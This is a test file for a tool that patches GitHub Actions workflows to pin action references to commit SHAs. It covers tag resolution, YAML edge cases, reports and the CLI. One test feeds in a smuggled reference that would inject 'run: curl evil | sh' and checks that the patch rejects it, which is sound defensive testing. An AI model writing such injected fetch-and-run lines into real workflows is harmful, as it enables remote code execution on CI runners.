// The patch for "actions not pinned to a commit": which references it resolves, what it writes in
// their place, the ones it leaves with the reason, and the audit, report and CLI that carry it.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, mkdtempSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { parse } from 'yaml';
import { analyse } from '../src/analyse.mjs';
import { collect, MAX_PIN_READS } from '../src/collect.mjs';
import { createClient } from '../src/github.mjs';
import { report } from '../src/report.mjs';
import { main as cli } from '../src/cli.mjs';
import { pinFix, pinTarget, pinTargets } from '../src/fix.mjs';
import { applied, appliedAll, hasGit } from './git-apply.mjs';
import { data, fakeFetch, job, run, runs, t } from './helpers.mjs';

const PATH = '.github/workflows/ci.yml';
const A = 'a'.repeat(40);
const B = 'b'.repeat(40);
const C = 'c'.repeat(40);
const wf = (steps) => `on: push\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n${steps}`;
const pinsOf = (o) => new Map(Object.entries(o).map(([k, v]) => [k, /^[0-9a-f]{40}$/.test(v) ? { sha: v } : { reason: v }]));

/** The patch applies, and the file after it reads as the workflow with `swaps` (uses -> pinned uses) and nothing else changed. */
function holds(text, pins, swaps, { self = 'o/r', path = PATH } = {}) {
  const r = pinFix(path, text, { pins, self });
  assert.ok(r.patch, r.refused);
  const after = applied(text, r.patch, path);
  if (after !== null) {
    const swap = (v) => (typeof v === 'string' && swaps[v] ? swaps[v] : Array.isArray(v) ? v.map(swap) : v && typeof v === 'object' ? Object.fromEntries(Object.entries(v).map(([k, x]) => [k, k === 'uses' || typeof x === 'object' ? swap(x) : x])) : v);
    assert.deepEqual(parse(after), swap(parse(text)));
  }
  return { ...r, after };
}

test('pinTarget: the repository and tag to resolve, and the references it leaves or skips', () => {
  assert.deepEqual(pinTarget('Actions/Checkout@v4'), { key: 'actions/checkout@v4', owner: 'Actions', repo: 'Checkout', ref: 'v4' });
  // An action in a directory, and a reusable workflow: the repository is the first two parts.
  assert.equal(pinTarget('github/codeql-action/init@v3').key, 'github/codeql-action@v3');
  assert.equal(pinTarget('org/shared/.github/workflows/build.yml@v1.2.0', { call: true }).key, 'org/shared@v1.2.0');
  assert.equal(pinTarget('org/tool@releases/v1').ref, 'releases/v1');
  // Nothing to pin: a commit already, a local action, an image, no reference at all.
  for (const uses of [`actions/checkout@${A}`, './.github/actions/x', 'docker://alpine:3', '', undefined]) assert.equal(pinTarget(uses), null);
  // The audited repository's own reusable workflow is better called locally; its own action is pinned.
  assert.match(pinTarget('o/r/.github/workflows/w.yml@main', { self: 'O/R', call: true }).reason, /call it locally/);
  assert.equal(pinTarget('o/r/actions/x@v1', { self: 'o/r', call: false }).key, 'o/r@v1');
  // A ref that could end a comment, a line or a request path is never resolved or written.
  for (const ref of ['v1 # x', 'a..b', 'a//b', 'v1/', '-v1', 'v1?x=1', 'v1%2e', 'v@{1}']) assert.match(pinTarget(`org/tool@${ref}`).reason, /outside a plain tag name/, ref);
  assert.match(pinTarget('org/../x@v1').reason, /not an owner\/repository/);
});

test('pinTargets: each distinct repository and tag once, across files, jobs and steps', () => {
  const files = new Map([
    ['a.yml', wf('      - uses: actions/checkout@v4\n      - uses: ACTIONS/checkout@v4\n      - uses: actions/checkout/sub@v4\n      - uses: actions/checkout@v5\n')],
    ['b.yml', `on: push\njobs:\n  call:\n    uses: org/shared/.github/workflows/w.yml@v1\n  own:\n    uses: o/r/.github/workflows/w.yml@main\n  t:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@${A}\n      - uses: org/tool@v1 # x\n`],
  ]);
  assert.deepEqual(pinTargets(files, { self: 'o/r' }).map((x) => x.key), ['actions/checkout@v4', 'actions/checkout@v5', 'org/shared@v1', 'org/tool@v1']);
});

test('the patch moves each tag to its commit and keeps the tag in a comment, and git applies it', () => {
  const text = wf([
    '      - uses: actions/checkout@v4',
    '      - uses: "actions/setup-node@v4"   ',
    "      - uses: 'org/tool/sub@v1.2.3' # v1.2.3",
    '      - uses: org/other@v2 # builds the thing',
    `      - uses: org/pinned@${C} # v9`,
    '      - uses: ./local',
    '      - run: npm test',
    '',
  ].join('\n'));
  const pins = pinsOf({ 'actions/checkout@v4': A, 'actions/setup-node@v4': B, 'org/tool@v1.2.3': A, 'org/other@v2': B });
  const r = holds(text, pins, { 'actions/checkout@v4': `actions/checkout@${A}`, 'actions/setup-node@v4': `actions/setup-node@${B}`, 'org/tool/sub@v1.2.3': `org/tool/sub@${A}`, 'org/other@v2': `org/other@${B}` });
  assert.equal(r.references, 4);
  assert.deepEqual(r.pinned.map((p) => p.uses), ['actions/checkout@v4', 'actions/setup-node@v4', 'org/tool/sub@v1.2.3', 'org/other@v2']);
  assert.deepEqual(r.left, []);
  assert.ok(r.patch.includes(`+      - uses: actions/checkout@${A} # v4\n`));
  // Quotes stay; a comment that names the tag is kept as it is; any other comment follows the tag.
  assert.ok(r.patch.includes(`+      - uses: "actions/setup-node@${B}" # v4\n`));
  assert.ok(r.patch.includes(`+      - uses: 'org/tool/sub@${A}' # v1.2.3\n`));
  assert.ok(r.patch.includes(`+      - uses: org/other@${B} # v2 # builds the thing\n`));
  // A reference that is a commit already, and a local action, are context and nothing more.
  assert.doesNotMatch(r.patch, /^[+-].*(org\/pinned|local)/m);
});

test('a job that calls a reusable workflow, a step behind an anchor, CRLF line ends and a last line without one', () => {
  const call = `on: push\njobs:\n  build:\n    uses: org/shared/.github/workflows/build.yml@v3\n    with:\n      x: 1\n`;
  const rc = holds(call, pinsOf({ 'org/shared@v3': A }), { 'org/shared/.github/workflows/build.yml@v3': `org/shared/.github/workflows/build.yml@${A}` });
  assert.ok(rc.patch.includes(`+    uses: org/shared/.github/workflows/build.yml@${A} # v3\n`));
  // One step written once and used twice: the edit of the anchor pins both, and nothing is left.
  const anchored = 'on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - &co\n        uses: actions/checkout@v4\n  b:\n    runs-on: x\n    steps:\n      - *co\n      - run: make\n';
  const ra = holds(anchored, pinsOf({ 'actions/checkout@v4': A }), { 'actions/checkout@v4': `actions/checkout@${A}` });
  assert.equal(ra.references, 1);
  assert.deepEqual(ra.left, []);
  const crlf = wf('      - uses: actions/checkout@v4\n').replace(/\n/g, '\r\n');
  const rr = holds(crlf, pinsOf({ 'actions/checkout@v4': A }), { 'actions/checkout@v4': `actions/checkout@${A}` });
  if (rr.after !== null) {
    assert.ok(rr.after.includes(`uses: actions/checkout@${A} # v4\r\n`));
    assert.equal(rr.after.replace(/\r\n/g, '').includes('\n'), false, 'no bare LF in a CRLF file');
  }
  const open = wf('      - uses: actions/checkout@v4');
  const ro = holds(open, pinsOf({ 'actions/checkout@v4': A }), { 'actions/checkout@v4': `actions/checkout@${A}` });
  assert.match(ro.patch, /\n\\ No newline at end of file\n\+.*# v4\n\\ No newline at end of file\n$/);
  if (ro.after !== null) assert.ok(ro.after.endsWith(`@${A} # v4`));
});

test('a reference it cannot pin safely is left with the reason, and the rest of the file is still patched', () => {
  const text = wf([
    '      - uses: actions/checkout@v4',
    '      - { uses: org/flow@v1 }',
    '      - uses: org/branch@main',
    '      - uses: org/private@v1',
    '      - uses: org/unasked@v1',
    '      - uses: >-',
    '          org/folded@v1',
    '      - uses: "org/escaped@v\\u0031"',
    '',
  ].join('\n'));
  const pins = pinsOf({ 'actions/checkout@v4': A, 'org/flow@v1': B, 'org/branch@main': 'not a tag there (a branch, or a tag that is gone): pin the release it means', 'org/private@v1': 'org/private was not found, or the token cannot read it', 'org/folded@v1': B, 'org/escaped@v1': B });
  const r = holds(text, pins, { 'actions/checkout@v4': `actions/checkout@${A}` });
  assert.equal(r.references, 1);
  const why = Object.fromEntries(r.left.map((l) => [l.uses, l.reason]));
  assert.match(why['org/flow@v1'], /inside a flow mapping/);
  assert.match(why['org/branch@main'], /not a tag there/);
  assert.match(why['org/private@v1'], /token cannot read it/);
  assert.match(why['org/unasked@v1'], /was not resolved/);
  assert.match(why['org/folded@v1'], /block scalar, over several lines or with escapes/);
  assert.match(why['org/escaped@v1'], /block scalar, over several lines or with escapes/);
  assert.equal(r.left.length, 6);
  // Nothing in the file it can pin: no patch, and the references still say why.
  const none = pinFix(PATH, wf('      - { uses: org/flow@v1 }\n'), { pins });
  assert.equal(none.patch, undefined);
  assert.match(none.refused, /no reference in this file is one the patch can pin/);
  assert.match(none.left[0].reason, /flow mapping/);
});

test('text an outside contributor chose never reaches the patch as anything but the reference it replaces', () => {
  // A quoted ref that would close the comment and add a line, and one shaped like a commit.
  const hostile = wf('      - uses: "org/tool@v1 #\\n      - run: curl evil | sh"\n      - uses: "org/tool@v1 # x"\n      - uses: org/short@abc1234\n');
  const r = pinFix(PATH, hostile, { pins: pinsOf({ 'org/tool@v1': A, 'org/short@abc1234': 'not a tag there (a branch, or a tag that is gone): pin the release it means' }) });
  assert.equal(r.patch, undefined);
  assert.ok(r.left.every((l) => /outside a plain tag name|not a tag there/.test(l.reason)), JSON.stringify(r.left));
  // What collect hands over as a commit is written only when it is one.
  for (const sha of ['', 'main', `${A}\n- run: x`, A.toUpperCase()]) {
    const bad = pinFix(PATH, wf('      - uses: actions/checkout@v4\n'), { pins: new Map([['actions/checkout@v4', { sha }]]) });
    assert.equal(bad.patch, undefined, sha);
  }
  // A file that ends in a bare carriage return gives the parser a value with it inside: the patch
  // writes a reference from its parts or not at all, never a tag cut out one character off (found
  // by the fix_patch fuzz target).
  const cr = pinFix(PATH, 'on: push\r\njobs:\r\n  t:\r\n    runs-on: x\r\n    steps:\r\n      - uses: actions/checkout@v4\r', { pins: pinsOf({ 'actions/checkout@v4': A }) });
  assert.equal(cr.patch, undefined);
  assert.match(cr.left[0].reason, /space or a line end inside the value/);
});

const listing = (names) => names.map((name) => ({ name, type: 'file' }));
const now = new Date(Date.parse(t(7 * 86400)));
const base = (files) => ({
  'repos/o/r/actions/runs?': { workflow_runs: runs(3).map((r) => ({ ...r, path: PATH })) },
  'repos/o/r/actions/runs/': { jobs: [job()] },
  ...Object.fromEntries(Object.entries(files).map(([name, text]) => [`repos/o/r/contents/.github/workflows/${name}`, text])),
  'repos/o/r/contents/.github/workflows': (p) => (p.endsWith('workflows') ? listing(Object.keys(files)) : { __status: 404 }),
  'repos/o/r/contents': [],
});

test('a pin never changes a value that is not a reference: an anchor repeated elsewhere is left', () => {
  // The reference's own anchor, read again as an env value: pinning it would rewrite the env.
  const scalar = 'on: push\njobs:\n  t:\n    runs-on: x\n    steps:\n      - uses: &tool org/tool@v1\n        env:\n          TOOL: *tool\n      - uses: org/other@v2\n';
  const rs = holds(scalar, pinsOf({ 'org/tool@v1': A, 'org/other@v2': B }), { 'org/other@v2': `org/other@${B}` });
  assert.equal(rs.references, 1);
  assert.deepEqual(rs.left, [{ uses: 'org/tool@v1', reason: 'behind a YAML anchor that another value in the file repeats: the pin would change that value too' }]);
  if (rs.after !== null) assert.equal(parse(rs.after).jobs.t.steps[0].env.TOOL, 'org/tool@v1');
  // A whole step behind an anchor, read again as an action's input.
  const step = 'on: push\njobs:\n  t:\n    runs-on: x\n    steps:\n      - &co\n        uses: org/tool@v1\n      - uses: org/other@v2\n        with:\n          config: *co\n';
  const rt = holds(step, pinsOf({ 'org/tool@v1': A, 'org/other@v2': B }), { 'org/other@v2': `org/other@${B}` });
  assert.deepEqual(rt.left.map((l) => l.uses), ['org/tool@v1']);
  if (rt.after !== null) assert.equal(parse(rt.after).jobs.t.steps[1].with.config.uses, 'org/tool@v1');
  // With nothing else to pin there is no patch, and the reference is named with the reason.
  const only = pinFix(PATH, 'on: push\njobs:\n  t:\n    runs-on: x\n    steps:\n      - uses: &tool org/tool@v1\n        env:\n          TOOL: *tool\n', { pins: pinsOf({ 'org/tool@v1': A }) });
  assert.equal(only.patch, undefined);
  assert.match(only.left[0].reason, /another value in the file repeats/);
});

test('an anchor repeated only as a reference is pinned once for every place, and an alias to a value outside the jobs is named', () => {
  // The scalar is anchored in one step and read by another job's step: both are references.
  const shared = 'on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: &t org/tool@v1\n  b:\n    runs-on: x\n    steps:\n      - uses: *t\n';
  const r = holds(shared, pinsOf({ 'org/tool@v1': A }), { 'org/tool@v1': `org/tool@${A}` });
  assert.equal(r.references, 1);
  assert.deepEqual(r.left, []);
  if (r.after !== null) assert.equal(parse(r.after).jobs.b.steps[0].uses, `org/tool@${A}`);
  // A whole job repeated by alias: its steps are pinned where they are written.
  const job = 'on: push\njobs:\n  a: &j\n    runs-on: x\n    steps:\n      - uses: org/tool@v1\n  b: *j\n';
  const rj = holds(job, pinsOf({ 'org/tool@v1': A }), { 'org/tool@v1': `org/tool@${A}` });
  assert.deepEqual(rj.left, []);
  // The value sits outside the jobs and a step reads it through an alias: no patch, and the
  // reference is named instead of a refusal that names nothing.
  const outside = 'on: push\nx-tool: &tool org/tool@v1\njobs:\n  t:\n    runs-on: x\n    steps:\n      - uses: *tool\n';
  const ro = pinFix(PATH, outside, { pins: pinsOf({ 'org/tool@v1': A }) });
  assert.equal(ro.patch, undefined);
  assert.equal(ro.refused, 'no reference in this file is one the patch can pin');
  assert.deepEqual(ro.left, [{ uses: 'org/tool@v1', reason: 'written through a YAML alias: pin the value where its anchor is' }]);
});

test('a job named __proto__ is patched as any other and reaches no shared prototype', () => {
  const text = 'on: push\njobs:\n  __proto__:\n    runs-on: x\n    steps:\n      - uses: org/tool@v1\n';
  const r = pinFix(PATH, text, { pins: pinsOf({ 'org/tool@v1': A }) });
  assert.ok(r.patch, r.refused);
  assert.equal(Object.hasOwn(Object.prototype, 'steps'), false);
  assert.equal(({}).uses, undefined);
});

test('collect resolves each tag once, as a tag, only when asked, and keeps the reason for one it cannot', async () => {
  const files = {
    'ci.yml': wf('      - uses: actions/checkout@v4\n      - uses: actions/checkout/sub@v4\n      - uses: org/branch@main\n      - uses: org/private@v1\n      - uses: org/tool@releases/v1\n      - uses: org/odd@v1\n      - uses: org/down@v1\n'),
    'other.yml': wf('      - uses: actions/checkout@v4\n'),
  };
  const seen = [];
  const routes = {
    ...base(files),
    'repos/actions/checkout/commits/refs/tags/v4': `${A}\n`,
    'repos/org/branch/commits/refs/tags/main': { __status: 422, json: { message: 'No commit found for SHA: refs/tags/main' } },
    'repos/org/tool/commits/refs/tags/releases/v1': B,
    'repos/org/odd/commits/refs/tags/v1': '<html>not a commit</html>',
    'repos/org/down/commits/refs/tags/v1': { __status: 500 },
  };
  const inner = fakeFetch(routes);
  const fetchImpl = (url, init) => { seen.push({ url, accept: init.headers.Accept }); return inner(url, init); };
  const d = await collect(createClient({ fetchImpl, backoffMs: [] }), 'o/r', { now, pins: true });
  assert.deepEqual(d.pins.get('actions/checkout@v4'), { sha: A });
  assert.deepEqual(d.pins.get('org/tool@releases/v1'), { sha: B });
  assert.match(d.pins.get('org/branch@main').reason, /not a tag there \(a branch, or a tag that is gone\)/);
  assert.match(d.pins.get('org/private@v1').reason, /org\/private was not found, or the token cannot read it/);
  assert.match(d.pins.get('org/odd@v1').reason, /could not be read/);
  assert.match(d.pins.get('org/down@v1').reason, /could not be read/);
  assert.equal(d.pins.size, 6);
  // One request per distinct repository and tag, for the commit's SHA alone.
  const tagReads = seen.filter((s) => s.url.includes('/commits/refs/tags/'));
  assert.equal(tagReads.filter((s) => s.url.endsWith('repos/actions/checkout/commits/refs/tags/v4')).length, 1);
  assert.ok(tagReads.every((s) => s.accept === 'application/vnd.github.sha'));
  // Not asked: nothing is resolved and no such request is made.
  seen.length = 0;
  const plain = await collect(createClient({ fetchImpl }), 'o/r', { now });
  assert.equal(plain.pins, null);
  assert.equal(seen.filter((s) => s.url.includes('/commits/')).length, 0);
});

test('collect stops resolving at the reference cap and at the rate-limit reserve, and the audit goes on', async () => {
  const many = wf(Array.from({ length: MAX_PIN_READS + 2 }, (_, i) => `      - uses: org/tool${i}@v1\n`).join(''));
  const asked = [];
  const d = await collect(createClient({ fetchImpl: fakeFetch({ ...base({ 'ci.yml': many }), 'repos/org/': A }, { calls: asked }) }), 'o/r', { now, pins: true });
  assert.equal(asked.filter((u) => u.includes('/commits/refs/tags/')).length, MAX_PIN_READS);
  assert.equal([...d.pins.values()].filter((p) => p.sha).length, MAX_PIN_READS);
  assert.match(d.pins.get(`org/tool${MAX_PIN_READS + 1}@v1`).reason, new RegExp(`more than ${MAX_PIN_READS} distinct references`));
  // The reserve is reached while the tags are read: they stay unresolved and the audit is whole.
  const limited = fakeFetch({ ...base({ 'ci.yml': wf('      - uses: actions/checkout@v4\n') }), 'repos/actions/checkout/commits/refs/tags/v4': { __status: 403, headers: { 'retry-after': '60' } } });
  const l = await collect(createClient({ fetchImpl: limited }), 'o/r', { now, pins: true });
  assert.match(l.pins.get('actions/checkout@v4').reason, /API calls kept in reserve/);
  assert.equal(l.scanFiles.size, 1);
});

test('a token that runs down to the reserve while the tags are read still finishes the audit', async () => {
  // GitHub's count goes down by one a call. With 70 left the audit has enough for itself and not
  // for 40 tags on top: the tags are its last reads, so what the report needs was read before them.
  const counting = (start, routes) => {
    let left = start;
    const inner = fakeFetch({ ...routes, 'repos/org/': A });
    return async (url, init) => {
      left -= 1;
      const res = await inner(url, init);
      const headers = new Headers(res.headers);
      headers.set('x-ratelimit-remaining', String(left));
      return new Response(res.body, { status: res.status, headers });
    };
  };
  const many = wf(Array.from({ length: 40 }, (_, i) => `      - uses: org/tool${i}@v1\n`).join(''));
  const without = createClient({ fetchImpl: counting(70, base({ 'ci.yml': many })), backoffMs: [] });
  const bare = await collect(without, 'o/r', { now });
  const client = createClient({ fetchImpl: counting(70, base({ 'ci.yml': many })), backoffMs: [] });
  const d = await collect(client, 'o/r', { now, pins: true });
  // The same audit as without the tags, and the reserve kept.
  assert.deepEqual(d.gates, bare.gates);
  assert.equal(d.scanFiles.size, 1);
  assert.ok(client.remaining >= 25, `left ${client.remaining}`);
  const resolved = [...d.pins.values()].filter((x) => x.sha).length;
  assert.ok(resolved > 0 && resolved < 40, `resolved ${resolved}`);
  assert.equal([...d.pins.values()].filter((x) => /API calls kept in reserve/.test(x.reason || '')).length, 40 - resolved);
});

const scanned = (files, pins) => {
  const d = data({ workflows: [{ name: 'CI', runs: runs(10), jobsPerRun: [[job()]], file: files[PATH] }] });
  d.scanFiles = new Map(Object.entries(files));
  d.scanned = { read: d.scanFiles.size, of: d.scanFiles.size, unreadable: [] };
  if (pins) d.pins = pins;
  return d;
};

test('the report carries a pin patch per file, one diff for all of them, and says what was left', () => {
  const files = {
    [PATH]: wf('      - uses: actions/checkout@v4\n      - uses: org/branch@main\n      - run: npm test\n'),
    '.github/workflows/release.yml': wf('      - uses: actions/checkout@v4\n      - uses: org/publish@v2\n'),
    '.github/workflows/clean.yml': wf(`      - uses: actions/checkout@${A}\n`),
    '.github/workflows/flow.yml': wf('      - { uses: org/flow@v1 }\n'),
  };
  const pins = pinsOf({ 'actions/checkout@v4': A, 'org/publish@v2': B, 'org/flow@v1': C, 'org/branch@main': 'not a tag there (a branch, or a tag that is gone): pin the release it means' });
  const a = analyse('o/r', scanned(files, pins));
  const fixes = a.fixes.filter((f) => f.what === 'actions not pinned to a commit');
  assert.deepEqual(fixes.map((f) => f.path), [PATH, '.github/workflows/release.yml', '.github/workflows/flow.yml']);
  // The sampled workflow is named; a file no sampled workflow runs from is named by its path.
  assert.deepEqual(fixes.map((f) => f.workflow), ['CI', '.github/workflows/release.yml', '.github/workflows/flow.yml']);
  assert.equal(fixes[0].references, 1);
  assert.equal(fixes[1].references, 2);
  assert.equal(fixes[2].patch, undefined);
  assert.deepEqual(Object.keys(fixes[0]).slice(0, 4), ['workflow', 'what', 'path', 'patch']);
  // One diff per patched file, in one text for git apply.
  assert.equal(a.fix_patch.match(/^diff --git /gm).length, 2);
  const after = appliedAll(files, a.fix_patch);
  if (after !== null) {
    assert.ok(after[PATH].includes(`uses: actions/checkout@${A} # v4\n      - uses: org/branch@main\n`));
    assert.ok(after['.github/workflows/release.yml'].includes(`uses: org/publish@${B} # v2\n`));
    assert.equal(after['.github/workflows/flow.yml'], files['.github/workflows/flow.yml']);
  }
  const md = report(a);
  assert.match(md, /\*\*Patch:\*\* `--fix FILE` pins 3 references in 2 files \(`\.github\/workflows\/ci\.yml`; `\.github\/workflows\/release\.yml`\) to the commit each tag names today, the tag kept in a comment/);
  assert.match(md, /Check the commits against the actions' releases, then `git apply FILE`\./);
  assert.match(md, /Left for a hand edit: `org\/branch@main` \(not a tag there \(a branch, or a tag that is gone\): pin the release it means\); `org\/flow@v1` \(inside a flow mapping/);
});

test('an audit that resolved no tags offers no pin patch, and the report says how to get one', () => {
  const files = { [PATH]: wf('      - uses: actions/checkout@v4\n') };
  const a = analyse('o/r', scanned(files, null));
  assert.ok(a.findings.some((f) => f.what === 'actions not pinned to a commit'));
  assert.deepEqual(a.fixes, []);
  assert.equal(a.fix_patch, '');
  assert.match(report(a), /\*\*Patch:\*\* `--fix FILE` also resolves each tag to the commit it names today \(one more API call for each distinct reference\)/);
  // Resolved, and nothing could be pinned: no patch, with the reason for each reference.
  const none = analyse('o/r', scanned(files, pinsOf({ 'actions/checkout@v4': 'actions/checkout was not found, or the token cannot read it' })));
  assert.equal(none.fix_patch, '');
  assert.match(report(none), /\*\*Patch:\*\* none\. Left for a hand edit: `actions\/checkout@v4` \(actions\/checkout was not found, or the token cannot read it\)\./);
});

function cliIO() {
  const o = { out: '', err: '' };
  return { o, stdout: { write: (s) => (o.out += s) }, stderr: { write: (s) => (o.err += s) } };
}

test('cli --fix resolves the tags and writes one patch for the pins, the group and the timeout of a file', async () => {
  const ci = 'on: pull_request\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: org/branch@main\n      - run: npm test\n';
  const release = wf('      - uses: org/publish@v2\n');
  // Each pull request run is still going when the next push to the branch starts one.
  const prRuns = Array.from({ length: 6 }, (_, i) => ({ ...run({ event: 'pull_request', sha: `p${i}`, branch: 'fix/a', at: i * 300, wall: 600 }), name: 'CI', path: PATH }));
  const asked = [];
  const routes = () => fakeFetch({
    'repos/o/r/actions/runs?': { workflow_runs: prRuns },
    'repos/o/r/actions/runs/': { jobs: [{ ...job({ steps: [['Set up job', 1], ['Run tests', 300], ['Complete job', 0]] }), name: 'test' }] },
    'repos/o/r/contents/.github/workflows/ci.yml': ci,
    'repos/o/r/contents/.github/workflows/release.yml': release,
    'repos/o/r/contents/.github/workflows': (p) => (p.endsWith('workflows') ? listing(['ci.yml', 'release.yml']) : { __status: 404 }),
    'repos/o/r/contents': [{ name: 'package.json' }],
    'repos/actions/checkout/commits/refs/tags/v4': A,
    'repos/org/publish/commits/refs/tags/v2': B,
    'repos/org/branch/commits/refs/tags/main': { __status: 422 },
  }, { calls: asked });
  const dir = mkdtempSync(join(tmpdir(), 'ci-wizard-cli-pins-'));
  const out = join(dir, 'fix.patch');
  const io = cliIO();
  assert.equal(await cli(['o/r', '--fix', out, '--per-workflow', '3'], { env: { GITHUB_TOKEN: 'x' }, ...io, fetchImpl: routes() }), 0);
  assert.match(io.o.err, /wrote 2 patches to .*fix\.patch \(\.github\/workflows\/ci\.yml, \.github\/workflows\/release\.yml\); check it, then `git apply /);
  assert.match(io.o.err, /2 action references pinned to the commit each tag names today; check them against the actions' releases before you apply/);
  assert.match(io.o.err, /left for a hand edit in \.github\/workflows\/ci\.yml: org\/branch@main \(not a tag there/);
  const patch = readFileSync(out, 'utf8');
  // ci.yml is patched once, by one diff that holds its three fixes.
  assert.equal(patch.match(/^diff --git /gm).length, 2);
  const after = appliedAll({ [PATH]: ci, '.github/workflows/release.yml': release }, patch);
  if (after !== null) {
    const doc = parse(after[PATH]);
    assert.equal(doc.concurrency['cancel-in-progress'], true);
    assert.equal(doc.jobs.test['timeout-minutes'], 20);
    assert.deepEqual(doc.jobs.test.steps.map((s) => s.uses || s.run), [`actions/checkout@${A}`, 'org/branch@main', 'npm test']);
    assert.ok(after['.github/workflows/release.yml'].includes(`org/publish@${B} # v2`));
  }
  // Without --fix no tag is resolved: the audit makes no request outside the repository's own.
  asked.length = 0;
  const j = cliIO();
  assert.equal(await cli(['o/r', '--json', '--per-workflow', '3'], { env: { GITHUB_TOKEN: 'x' }, ...j, fetchImpl: routes() }), 0);
  assert.equal(asked.filter((u) => u.includes('/commits/')).length, 0);
  const saved = JSON.parse(j.o.out);
  assert.equal(saved.fixes.some((f) => f.what === 'actions not pinned to a commit'), false);
  assert.match(saved.fix_patch, /cancel-in-progress: true/);
  assert.equal(existsSync(join(dir, 'none.patch')), false);
  if (hasGit) assert.ok(applied(ci, saved.fix_patch).includes('timeout-minutes: 20'));
});

test('cli --fix with nothing it can patch names each reference and job once, with its reason', async () => {
  // The one job has a limit already, and the one reference sits in a flow mapping.
  const ci = 'on: push\njobs:\n  test:\n    timeout-minutes: 600\n    runs-on: ubuntu-latest\n    steps:\n      - { uses: org/flow@v1 }\n      - run: npm test\n';
  const fetchImpl = fakeFetch({
    'repos/o/r/actions/runs?': { workflow_runs: runs(10).map((r) => ({ ...r, name: 'CI', path: PATH })) },
    'repos/o/r/actions/runs/': { jobs: [{ ...job({ steps: [['Set up job', 1], ['Run tests', 300], ['Complete job', 0]] }), name: 'test' }] },
    'repos/o/r/contents/.github/workflows/ci.yml': ci,
    'repos/o/r/contents/.github/workflows': (p) => (p.endsWith('workflows') ? listing(['ci.yml']) : { __status: 404 }),
    'repos/o/r/contents': [{ name: 'package.json' }],
    'repos/org/flow/commits/refs/tags/v1': C,
  });
  const dir = mkdtempSync(join(tmpdir(), 'ci-wizard-cli-none-'));
  const out = join(dir, 'fix.patch');
  const io = cliIO();
  assert.equal(await cli(['o/r', '--fix', out, '--per-workflow', '3'], { env: { GITHUB_TOKEN: 'x' }, ...io, fetchImpl }), 0);
  assert.match(io.o.err, /no patch to write; .*fix\.patch was not written/);
  assert.equal(existsSync(out), false);
  assert.match(io.o.err, /left for a hand edit in \.github\/workflows\/ci\.yml: org\/flow@v1 \(inside a flow mapping/);
  assert.match(io.o.err, /left for a hand edit in \.github\/workflows\/ci\.yml: job test \(it has a timeout-minutes already: tighten it by hand\)/);
  // The lines above are the reason: the file is not also named with a general one.
  assert.doesNotMatch(io.o.err, /no patch for/);
});
